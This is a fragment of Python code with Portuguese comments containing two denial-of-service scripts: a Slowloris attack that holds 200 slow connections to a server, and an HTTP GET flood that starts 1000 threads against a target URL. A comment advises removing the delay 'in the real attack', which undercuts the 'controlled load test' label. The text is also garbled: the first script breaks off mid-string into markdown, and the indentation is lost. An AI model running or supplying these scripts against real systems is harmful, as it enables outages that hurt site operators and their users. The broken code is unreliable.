import socket
import threading
import time

URL = "192.168.1.100" # Sem http://
PORT = 80
THREADS = 200 # 200 conexões lentas

def slowloris():
while True:
try:
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect((URL, PORT))
sock.send(b"GET / HTTP/1.1\r\nHost: " + URL.encode() + b"\r\n")
sock.send(b"User-Agent: Slowloris\r\n### **HTTP Flood (Teste de Carga Controlada)**
**Ação:** Enviar requisições HTTP GET/POST em loop massivo.
**Meio:** Python + `requests` com threads.
**Tempo:** 10 segundos (configurável).

---

#### **Código: HTTP Flood com GET (Simulação)**
**Objetivo:** Sobrecarregar um servidor web com requisições válidas.

```python
import requests
import threading
import time

url_alvo = "https://exemplo.com/" # Use um servidor local (ex: http://localhost:8000)
intervalo = 0.001 # Delay entre requisições (ajuste para 0.0 no ataque real)

def ataque():
while True:
try:
requests.get(url_alvo, timeout=0.1)
except:
pass

for _ in range(1000): # 1000 threads = alta carga
threading.Thread(target=ataque, daemon=True).start()
